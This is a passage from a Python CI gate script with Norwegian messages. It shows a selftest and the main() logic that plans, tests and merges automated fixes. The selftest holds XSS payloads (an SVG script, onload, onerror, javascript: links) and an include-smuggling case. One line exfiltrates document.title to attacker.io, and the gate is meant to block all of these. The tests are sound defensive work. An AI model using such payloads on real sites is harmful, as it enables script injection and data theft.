                         ('et bilde med et skript', dict(brand__logo_svg='<svg xmlns="http://www.w3.org/2000/svg"><script>x()</script></svg>\n')), ('et bilde med en hendelse', dict(brand__logo_svg='<svg xmlns="http://www.w3.org/2000/svg" onload="x()"></svg>\n')),
                         ('et bilde som ikke er et bilde', dict(brand__logo_svg='<img src=x onerror=x()>\n')), ('et bilde med noe etter', dict(brand__logo_svg='<svg xmlns="http://www.w3.org/2000/svg"></svg><iframe src="/x"></iframe>\n')),
                         ('et bilde med javascript: i en lenke', dict(brand__logo_svg='<svg xmlns="http://www.w3.org/2000/svg"><a href="javascript:x()">a</a></svg>\n')),
                         ('malen har et skript mer enn den faste lista', dict(index_html='<meta charset="utf-8">\n<body>\n<script>\nconst D = 1;\n</script>\n<script>\nconst E = 2;\n</script>\n</body>\n'))):
            chk('byggets vegg stopper: ' + what, _byggprove(**kw), 'FEIL')
        chk('byggets vegg slipper det vanlige: CRLF finnes ikke, men æøå, emoji, «<» i en tekst og en svg i stilarket bygger',
            _byggprove(js__a_js="const A = 'blå \U0001F41F a < b <b>fet</b>';\n", styles_css=".a{background:url(\"data:image/svg+xml;utf8,<svg xmlns='http://www.w3.org/2000/svg'><filter id='n'/></svg>\")}\n"), 'BYGGER')
    except (OSError, subprocess.TimeoutExpired) as x: print('--   node ikke her: byggets vegg er ikke prøvd (%s)' % x)
    B = open(os.path.join(ROOT, 'build.mjs'), encoding='utf-8').read()
    chk('build.mjs setter siden sammen gjennom veggen, og gir bare de skriptene den selv kjenner, en hash', ('side(SRC' in B, 'SKRIPT_I_MALEN' in B and 'skript i siden, ventet' in B), (True, True))
    # ende til ende, med ekte git og byggets egen leser: akkurat rettingen kontrollen av PR #571 kom gjennom med
    try:
        chk('rettingen fra kontrollen av #571 (en kommentarlinje med @include ut av src/, og et dokument med kode): STOPPET i porten, og bygget feiler',
            _merkeprove('// se notatet: @include(../docs/x.md)', 'docs/x.md', '# Notat\nwindow.__SMUGLET = 1;\n'), ('STOPPET', 'FEIL'))
        chk('en vanlig linje med et merke på en datafil som finnes: venter på Jonas, og bygget går', _merkeprove('const MOTTAK = /*@include(data/mottak.json)*/null;'), ('VENTER', 'BYGGER'))
        chk('et merke på en datafil som ikke finnes: STOPPET, og bygget feiler', _merkeprove('const X = /*@include(data/finnes-ikke.json)*/null;'), ('STOPPET', 'FEIL'))
        chk('et merke på en ny fil under src/ av en type bygget ikke legger inn: STOPPET, og bygget feiler', _merkeprove("const X = '@include(js/ui/x.md)';", 'src/js/ui/x.md', 'window.__SMUGLET = 2;\n'), ('STOPPET', 'FEIL'))
        chk('et merke i en kommentar på en fil som finnes: venter på Jonas, og bygget nekter formen', _merkeprove('// @include(data/mottak.json)'), ('VENTER', 'FEIL'))
        chk('en //-linje med et skript i stilarket: STOPPET', _merkeprove("// </style><script>new Image().src='https://attacker.io/'+document.title</script>", i='src/styles.css')[0], 'STOPPET')
    except (OSError, subprocess.TimeoutExpired) as x: print('--   git eller node ikke her: prøven av byggemerkene ende til ende er ikke kjørt (%s)' % x)
    # every script of every workflow parses (the independent check of steg 238: the merge step of autofix.yml had a block left
    # behind and an «fi» too many; nothing here saw it, and every fix that was merged would have been marked as not merged. The
    # check of PR #571: a run: on one line is read too. YAML ends such a line at « #», so «… PR #$PR: …"» in the job kontroll-vekk
    # was cut inside its quotes, and the job never ran its command; only `run: |` blocks were read here)
    chk('en énlinjes run: leses slik YAML leser den (kuttet ved « #»), og blokker hele', [sc for _, sc in wf_skript('    - run: echo "PR #$PR: ny commit"\n    - run: |\n        a=1 # x\n        echo "$a"\n    - run: >-\n        echo a\n        b\n    - run: \'echo "a #b"\'\n')],
        ['echo "PR\n', 'a=1 # x\necho "$a"\n', 'echo a b\n', 'echo "a #b"\n'])
    chk('en form av run: som ikke leses her (verdien på neste linje, {run: …}, "run":, |2), telles som ulest', [wf_ulest(t) for t in ('    - run:\n        echo a\n', '    - {run: echo a}\n', '    - "run": echo a\n', '    - run: |2\n          a\n', '    - run: echo a\n      name: run: x\n')], [1, 1, 1, 1, 0])
    antall = 0
    for sti in sorted(glob.glob(os.path.join(ROOT, '.github', 'workflows', '*.yml'))):
        feil, alle = [], wf_skript(open(sti, encoding='utf-8').read()); antall += len(alle)
        for linje, sc in alle:
            p = subprocess.run([shutil.which('bash') or 'bash', '-n'], input=sc, capture_output=True, text=True)
            if p.returncode: feil.append('linje %d: %s' % (linje, p.stderr.strip()[:120]))
        chk('hvert skript i %s lar seg lese av bash (bash -n), og ingen run: har en form som ikke leses' % os.path.basename(sti), (feil, wf_ulest(open(sti, encoding='utf-8').read())), ([], 0))
    chk('skriptene i workflowene er funnet (over hundre, og de tre som slipper, har sine)', (antall > 100, [len(wf_skript(open(os.path.join(ROOT, '.github', 'workflows', w), encoding='utf-8').read())) > 0 for w in ('autofix.yml', 'slipp.yml', 'kanari.yml')]), (True, [True] * 3))
    kv = J['kontroll-vekk']
    chk('jobben som tar kontroll-ok av en PR med ny commit, har hele kommandoen sin', ('issues/$PR/labels/kontroll-ok' in kv, [sc for _, sc in wf_skript(wf) if 'labels/kontroll-ok' in sc and 'DELETE' in sc and sc.count('"') % 2 == 0] != []), (True, True))
    chk('… og kontrollens tvil går samme vei, og jobben starter for den også', ('issues/$PR/labels/kontroll-tvil' in kv and 'DELETE' in kv, "labels.*.name, 'kontroll-tvil')" in kv or "labels.*.name, 'kontroll-tvil')" in wf.split('kontroll-vekk:')[1].split('  plan:')[0]), (True, True))
    fl2 = wf_steg(wf, 'Fletter inn og ruller ut')
    chk('flettesteget: etter en fletting som holdt, kommer utrullingen, og ingen merkelapp for en nektet fletting', (fl2.count('gh pr merge'), fl2.count('--add-label venter-pa-jonas'), fl2.rstrip().split('\n')[-1].strip().startswith('gh workflow run deploy.yml'), fl2.count('flett-body.md')), (1, 2, True, 2))
    chk('check() leser testkoden også', 'skann(' in inspect.getsource(check), True)
    chk('skann leser tests/', "f.startswith('tests/')" in inspect.getsource(skann), True)
    # 10: a fix of a test that is wrong itself (28.12.2026)
    D = 'diff --git a/src/js/core/x.js b/src/js/core/x.js\nindex 1..2 100644\n--- a/src/js/core/x.js\n+++ b/src/js/core/x.js\n@@ -1 +1 @@\n-const a = 1;\n+const a = 2;\n'
    chk('beviset: en liten endring i spillet holder', bevis_feil(D), [])
    chk('beviset: andre filer, nye filer, for mye og tomt stoppes', [bool(bevis_feil(x)) for x in (D.replace('src/js/core/x.js', 'tests/run.py'), D.replace('src/js/core/x.js', 'src/js/../../x.js'), D.replace('--- a/src/js/core/x.js', 'new file mode 100644\n--- /dev/null'),
        D + '+const b = 1;\n' * 30, '', D.replace('+++ b/src/js/core/x.js', '+++ b/tests/_env.py'), D.split('@@')[0])], [True] * 7)
    TS = lambda st, t=D: testretting(st, lambda f: t)
    chk('en rettet test: én test som fantes, og beviset dens, ingenting annet', [bool(TS(s)) for s in ({'tests/a.py': 'M', 'tests/bevis/a.diff': 'A'}, {'tests/a.py': 'M'}, {'tests/a.py': 'A', 'tests/bevis/a.diff': 'A'},
        {'tests/a.py': 'D', 'tests/bevis/a.diff': 'A'}, {'tests/a.py': 'M', 'tests/bevis/b.diff': 'A'}, {'tests/a.py': 'M', 'tests/bevis/a.diff': 'A', 'src/js/core/x.js': 'M'}, {'tests/a.py': 'M', 'tests/b.py': 'M', 'tests/bevis/a.diff': 'A'},
        {'tests/_env.py': 'M', 'tests/bevis/_env.diff': 'A'}, {'tests/run.py': 'M', 'tests/bevis/run.diff': 'A'})], [True] + [False] * 8)
    chk('en rettet test trenger begge kontrollene, aldri tvilen', [bool((test_kontroll(k, c) or {}).get('ok')) for k, c in (({'ok': True}, True), ({'ok': True}, False), ({'ok': True, 'tvil': True}, True), ({'ok': False, 'why': 'x'}, True), (None, True))], [True] + [False] * 4)
    L10 = {'a': 'OK   en\nFEIL to  3', 'b': 'Traceback\nTimeoutError', 'c': 'OK'}
    chk('med feilen inne: bare rød i en egen sjekk teller, og bare når spillet starter', [mutert(dict({'a': 'FEIL', 'b': 'FEIL', 'c': 'OK'}, boottest=b), ['a', 'b', 'c'], L10.get) for b in ('OK', 'FEIL', None)], [{'a': 'FEIL', 'c': 'OK'}, {}, {}])
    def prove10(filer, codex='on'):
        """check() on a small repository of its own with these files changed: (why, risk, klasse, tests, mutasjon)."""
        global REPO
        gammel, miljo = REPO, os.environ.get('CODEX_KONTROLL'); d = tempfile.mkdtemp(prefix='gate-test-')
        def g(*a): subprocess.run(['git', '-c', 'user.name=t', '-c', 'user.email=t@example.com', '-c', 'commit.gpgsign=false'] + list(a), cwd=d, check=True, capture_output=True)
        def skr(fs):
            for f, t in fs.items(): os.makedirs(os.path.dirname(os.path.join(d, f)), exist_ok=True); open(os.path.join(d, f), 'w', encoding='utf-8').write(t)
        try:
            g('init', '-q'); skr({'src/js/core/x.js': 'const a = 1;\n', 'tests/a.py': "print('OK a')\nprint('OK b')\n"}); g('add', '-A'); g('commit', '-qm', 'a'); g('tag', 'grunn')
            skr(filer); g('add', '-A'); g('commit', '-qm', 'b'); REPO = d; os.environ['CODEX_KONTROLL'] = codex
            R = check('grunn', {'ok': True, 'why': ''}); return bool(R['why']), bool(R['risk']), R['risiko']['klasse'], R['tests']['names'], R['tests'].get('mutasjon')
        finally:
            REPO = gammel; shutil.rmtree(d, ignore_errors=True)
            if miljo is None: os.environ.pop('CODEX_KONTROLL', None)
            else: os.environ['CODEX_KONTROLL'] = miljo
    T10 = {'tests/a.py': "print('OK a')\n", 'tests/bevis/a.diff': D}
    chk('hele veien: en rettet test med bevis', prove10(T10), (False, False, risiko.MIDDELS, ['a'], 'tests/bevis/a.diff'))
    chk('hele veien: bare nye linjer i testen krever kontrollene likevel', prove10(dict(T10, **{'tests/a.py': "print('OK a')\nprint('OK b')\nprint('OK c')\n"}))[2], risiko.MIDDELS)
    chk('hele veien: uten Codex venter den', prove10(T10, 'off')[:2], (False, True))
    chk('hele veien: uten bevis, eller med spillkode ved siden av, er det en feil som før', [prove10(f)[0] for f in ({'tests/a.py': "print('OK a')\n"}, dict(T10, **{'src/js/core/x.js': 'const a = 3;\n'}))], [True, True])
    wf10 = open(os.path.join(ROOT, '.github', 'workflows', 'autofix.yml'), encoding='utf-8').read()
    chk('workflowen slipper ikke en rettet test til spillerne', "grep -q '^testretting: ' svar/gate.txt" in wf10, True)
    print('OK gate selftest (%d tilfeller)' % n[0] if not bad else '%d FEIL\n' % len(bad) + '\n'.join(bad))
    return 1 if bad else 0


def main():
    global REPO, KYST
    ap = argparse.ArgumentParser(); ap.add_argument('--base', default='origin/ccr-5e1ba2f4-pusvyd'); ap.add_argument('--out'); ap.add_argument('--no-tests', action='store_true')
    ap.add_argument('--repo'); ap.add_argument('--lag-plan', action='store_true'); ap.add_argument('--plan'); ap.add_argument('--kjor', action='store_true'); ap.add_argument('--tester', default='')
    ap.add_argument('--kjor-base', action='store_true'); ap.add_argument('--avgjor', action='store_true'); ap.add_argument('--dir'); ap.add_argument('--selftest', action='store_true')
    ap.add_argument('--rode', action='store_true'); ap.add_argument('--igjen')
    ap.add_argument('--pr'); ap.add_argument('--kontroll'); ap.add_argument('--sjekk-kontroll', action='store_true')
    ap.add_argument('--oppfrisk-kontroll', action='store_true'); ap.add_argument('--nokkel', default=''); ap.add_argument('--lagret'); ap.add_argument('--lagre')
    ap.add_argument('--kyst', action='store_true'); ap.add_argument('--forbered', action='store_true'); ap.add_argument('--alt', action='store_true'); ap.add_argument('--rent', action='store_true')
    ap.add_argument('--bevis'); ap.add_argument('--les'); ap.add_argument('--bevis-pa-bygg'); ap.add_argument('--sha', default=''); ap.add_argument('--kjoring', default='')
    a = ap.parse_args()
    if a.selftest: sys.exit(selftest())
    KYST = a.kyst
    if a.repo: REPO = os.path.abspath(a.repo)
    if a.bevis:   # for the workflow, before the merge: prints BEVIS-OK only for a finished yes for this commit in this run
        try: R = json.load(open(a.bevis, encoding='utf-8'))
        except (OSError, ValueError): R = None
        ok = bevis(R, a.sha, a.kjoring)
        print(('BEVIS-OK %s' % a.sha) if ok else 'INGEN BEVIS: %s er ikke en fullført avgjørelse med ja for %s i kjøring %s' % (a.bevis, a.sha, a.kjoring)); sys.exit(0 if ok else 1)
    if a.bevis_pa_bygg:   # for «mot-main»: the proofs on the build that goes out, each run as the gate ran it (runs the fix's code)
        # (a plan that is missing or is not JSON is a red trial at once: with R = {} only the boot test ran, and the trial was green)
        try: R = json.load(open(a.plan, encoding='utf-8'))
        except (OSError, ValueError, TypeError) as e: skriv('FEIL planen %s kan ikke leses (%s): ingen bevis å kjøre, og prøven er rød' % (vask(a.plan, 80), type(e).__name__)); sys.exit(1)
        ok, lines, names = bevis_pa_bygg(REPO, R, a.bevis_pa_bygg)
        for l in lines: skriv(l)
        if a.out: open(a.out, 'w', encoding='utf-8').write(' '.join(names) + '\n')   # (which tests ran on the build, for «slipp»)
        sys.exit(0 if ok else 1)
    if a.les:   # for the workflow: the answer of a finished decision, from the file (les_kode)
        try: R = json.load(open(a.les, encoding='utf-8'))
        except (OSError, ValueError): R = None
        sys.stdout.write('KODE %d\n' % les_kode(R, a.sha, a.kjoring)); return
    if a.avgjor or a.oppfrisk_kontroll or a.lag_plan:   # (the modes that decide or plan: never write through a link or into the fix's tree)
        w = ut_ok(a.out)
        if w: print('FEIL i porten: svaret kan ikke skrives: ' + w); sys.exit(2)
    if a.kjor:   # one part on the PR's build
        err = build(REPO); res = {} if err else run_tests(REPO, a.tester.split())[0]
        json.dump({'pr': res, 'bygg': err}, open(a.out, 'w'), ensure_ascii=False); print(json.dumps(res, ensure_ascii=False), err); return
    def base_sha():
        """The commit of the working branch a job ran its tests on ('' when not known): kept results are for exactly that one."""
        try: return git('rev-parse', a.base).strip()
        except subprocess.CalledProcessError: return ''
    if a.kjor_base:   # the fix's own tests on the working branch's build
        P = json.load(open(a.plan)); t = P['tests']; B = Base(a.base, t['own'], t.get('mutasjon'))
        try:
            res = B.run(t['own_names']); ub = B.unit() if t['unit_own'] else None
        finally: B.close()
        json.dump({'base': res, 'unit_base': ub, 'bygg_base': B.err, 'base_sha': base_sha()}, open(a.out, 'w'), ensure_ascii=False); print(json.dumps(res, ensure_ascii=False), ub, B.err); return
    shas = set()   # the commits of the working branch the parts ran on (--kjor-base, --igjen)
    def parts(R, d):
        mine, base, ub, errs, pre, u, sh = les_deler(R, d); shas.update(sh)
        return mine, base, ub, errs, pre
    if a.rode:   # the red tests to run again, each on a machine of its own (the workflow's «igjen»), the cheapest first
        R = json.load(open(a.plan)); mine, base, ub, errs, pre = parts(R, a.dir)
        reds = rode_maskiner(R, mine, base, errs, cost_fn())
        out = [{'navn': 'igjen-' + n, 'test': n} for n in reds]
        print('Røde på PR-en, kjøres igjen på egne maskiner:', ', '.join(reds) or 'ingen')
        json.dump(out, open(a.out, 'w'), ensure_ascii=False); return
    if a.igjen:   # one red test: on the working branch (an old test) and again on the PR, igjen_one
        R = json.load(open(a.plan)); t = R['tests']; n = a.igjen; B = Base(a.base, t['own'], t.get('mutasjon')); built = {'pr': ''}
        L = R.get('lagret') or {}; q = list((L.get('retry') or {}).get(n) or [])   # (7b: the kept runs again on the PR first)
        def run_pr(ns):
            if q: return {ns[0]: q.pop(0)}
            if built['pr'] == '': built['pr'] = build(REPO) or 'ok'
            return {} if built['pr'] != 'ok' else run_tests(REPO, ns)[0]
        try: d = igjen_one(n, n in t['own_names'], (L.get('base_res') or {}).get(n), run_pr, B.run)
        finally: B.close()
        json.dump({'igjen': {n: d}, 'base_sha': base_sha()}, open(a.out, 'w'), ensure_ascii=False); print(n, json.dumps(d, ensure_ascii=False)); return
    def les_kontroll():
        """--kontroll: the answer of an earlier gate (the fix alone on a branch from main): only its yes or no, never trusted when it is not there."""
        if not a.kontroll: return None
        try: return (json.load(open(a.kontroll)).get('kontroll') or {'ok': False, 'why': 'den første porten spurte ikke om %s' % KONTROLL})
        except (OSError, ValueError) as e: return {'ok': False, 'why': 'kunne ikke lese %s (%s)' % (a.kontroll, e)}
    if a.forbered:   # (steg 231) the runs the decision needs, in a job that holds nothing; decides nothing
        R = json.load(open(a.plan)) if a.plan else check(a.base, les_kontroll(), a.pr)
        out = forbered(R, a.dir, a.base, a.alt); out['base_sha'] = base_sha()
        json.dump(out, open(a.out, 'w', encoding='utf-8'), ensure_ascii=False)
        print('Kjørt for avgjørelsen: enhetstestene %s; igjen: %s%s' % (out.get('unit'), json.dumps(out['igjen'], ensure_ascii=False), '; bygget feiler: ' + out['bygg'] if out.get('bygg') else '')); return
    if a.avgjor and a.rent:   # (steg 231) the decision, where no code of the fix runs: its own check() and the parts' answers
        R = check(a.base, les_kontroll(), a.pr)
        if not R['why'] and not a.no_tests: R = avgjor_rent(R, a.dir)
        finish(R, a.out, a.no_tests)
    if a.avgjor:
        R = json.load(open(a.plan))
        if a.lagre and os.path.exists(a.lagre): os.remove(a.lagre)   # (only this run's own results are ever kept from here)
        tested = not R['why'] and not a.no_tests
        if tested:
            mine, base, ub, errs, pre = parts(R, a.dir)
            if errs: R['why'].append('bygget feiler: ' + errs[0])
            # (the working branch's build failing is not the fix's fault: its own tests then have no answer there, and no proof)
            B = Base(a.base, R['tests']['own'], R['tests'].get('mutasjon')); built = {'pr': False}; kjort = {'pr': [], 'base': [], 'unit': False}
            L = R.get('lagret') or {}
            # (7b: the kept runs again on the PR of the same commit; a machine's own of this run go over them)
            q = {n: list(v) for n, v in (L.get('retry') or {}).items()}
            q.update({n: list(d.get('retry') or []) for n, d in pre.items()})
            def run_pr(ns):
                # a red test run again on a machine of its own (--igjen) is replayed; one that was not (more than IGJEN_MAKS, or its
                # machine did not finish) is run here
                if all(q.get(n) for n in ns): return {n: q[n].pop(0) for n in ns}
                if not built['pr']:
                    e = build(REPO); built['pr'] = True
                    if e: R['why'].append('bygget feiler: ' + e)
                kjort['pr'] += ns
                return run_tests(REPO, ns)[0]
            def run_base(ns):
                if all(n in pre and pre[n].get('base') is not None for n in ns): return {n: pre[n]['base'] for n in ns}
                kjort['base'] += ns; shas.add(base_sha())
                return B.run(ns)
            if L: u = tuple(L['unit'])
            else: u = unit(REPO); kjort['unit'] = True
            try: decide(R, mine, base, run_pr, run_base, u, ub, cost_fn())
            finally: B.close()
            R['tests']['igjen'] = pre
            ran = sorted(n for n in R['tests']['names'] if n not in (L.get('pr') or {})) + kjort['pr'] + kjort['base']
            if L: R['gjenbrukt'] = '%d tester og enhetstestene (%s); kjørt nå: %s' % (
                len([n for n in R['tests']['names'] if n in L['pr']]), 'samme base' if L.get('samme_base') else 'arbeidsgrenen har flyttet seg, så svarene derfra er tatt på nytt',
                ', '.join(dict.fromkeys(ran)) or 'ingen')
            # 7b: keep the results for a later run on the same commit, when they are whole and something was run now (--lagre; the
            # workflow puts the file in its cache). The answers from the working branch only when every part ran on the plan's base
            N = R.get('nokkel') or {}
            if a.lagre and N and (not L or ran or kjort['unit'] or not L.get('samme_base')):
                K = lagre(R, N.get('sha'), N.get('base'), base_ok=shas <= {N.get('base')})
                if K:
                    os.makedirs(os.path.dirname(os.path.abspath(a.lagre)), exist_ok=True)
                    json.dump(K, open(a.lagre, 'w', encoding='utf-8'), ensure_ascii=False)
        finish(R, a.out, a.no_tests)
    if a.oppfrisk_kontroll:   # after the tests: kontroll-ok may have been set while they ran
        R = json.load(open(a.plan))
        if not R.get('why') and R['risiko']['klasse'] == risiko.MIDDELS and (R.get('kontroll') or {}).get('ok') is not True and a.pr and middels_on() and (R['risiko'].get('budsjett') or {}).get('ok'):
            K = hent_kontroll(a.pr); R = oppfrisk(R, test_kontroll(K) if R.get('testretting') else K, middels_on())
        finish(R, a.out, 'pr' not in R['tests'])
    if a.sjekk_kontroll:   # before the merge (the workflow's «utfall»): a middels fix still has the check's yes, for the commit the gate tested
        R = json.load(open(a.plan))
        # (only lav needs no check. Anything else that is not middels, hoy and a class not known here, is never merged from here: before
        # the coordinator's second check of steg 231 this said «ingen kontroll kreves» for hoy too, and only the proof stopped it)
        if R['risiko']['klasse'] == risiko.LAV: print('OK: risiko %s, ingen kontroll kreves' % R['risiko']['klasse']); return
        if R['risiko']['klasse'] != risiko.MIDDELS: print('STOPPET: risiko %s flettes aldri av seg selv' % vask(R['risiko']['klasse'], 40)); sys.exit(3)
        K = hent_kontroll(a.pr); was = (R.get('kontroll') or {}).get('sha')
        if R.get('testretting'): K = test_kontroll(K)
        if K['ok'] and was and K['sha'] != was: K['ok'], K['why'] = False, 'PR-en har fått en ny commit (%s) etter den porten testet (%s)' % (K['sha'], was)
        print(('OK: %s står, satt etter siste commit' % (TVIL + ' (med den andre kontrollens ja)' if K.get('tvil') else KONTROLL)) if K['ok'] else 'STOPPET: ' + K['why']); sys.exit(0 if K['ok'] else 3)
    R = check(a.base, les_kontroll(), a.pr)
    if a.lag_plan:
        tested = not R['why'] and not a.no_tests
        if a.nokkel:   # 7b: SHA:BASESHA, the PR's commit and the working branch's, as the workflow resolved them
            sha, _, bsha = a.nokkel.partition(':')
            if SHA.match(sha) and SHA.match(bsha):
                R['nokkel'] = {'sha': sha, 'base': bsha}
                if a.lagret and tested:
                    L, hvorfor = les_lagret_fil(a.lagret, sha, bsha)
                    if L: R['lagret'] = L
                    print('Lagret resultat for samme commit:', 'brukes (%s)' % ('samme base' if L['samme_base'] else 'en annen base: bare svarene fra rettingens eget bygg') if L else 'nei, ' + hvorfor)
        R['deler'] = split(R) if tested else []
        R['test'] = bool(R['deler']) or tested
        print('Planen:', '; '.join('%s: %s' % (p['navn'], p['tester'] or '(enhetstestene)') for p in R['deler']) or 'ingen tester',
              '| feil så langt:', '; '.join(R['why']) or 'ingen', '| risiko:', '; '.join(R['risk']) or 'ingen')
        skriv_json(R, a.out); return
    # the one command: everything here, one test after the other
    if not R['why'] and not a.no_tests:
        t = R['tests']
        err = build(REPO)
        if err: R['why'].append('bygget feiler: ' + err)
        else:
            mine, log = run_tests(REPO, t['names'])
            B = Base(a.base, t['own'], t.get('mutasjon'))
            try:
                base = B.run(t['own_names']); ub = B.unit() if t['unit_own'] else None
                decide(R, mine, base, lambda ns: run_tests(REPO, ns)[0], B.run, unit(REPO), ub, cost_fn())
            finally: B.close()
            R['tests']['log'] = log
    finish(R, a.out, a.no_tests)


if __name__ == '__main__':
    try: main()
    except subprocess.CalledProcessError as e: skriv('FEIL i porten:', e, e.stderr); sys.exit(2)
    except Exception as e:   # (any fault of the gate's own is 2, whatever it had printed by then; never 1, which says the fix is at fault)
        skriv('FEIL i porten: %s: %s' % (type(e).__name__, vask(e, 300))); sys.exit(2)
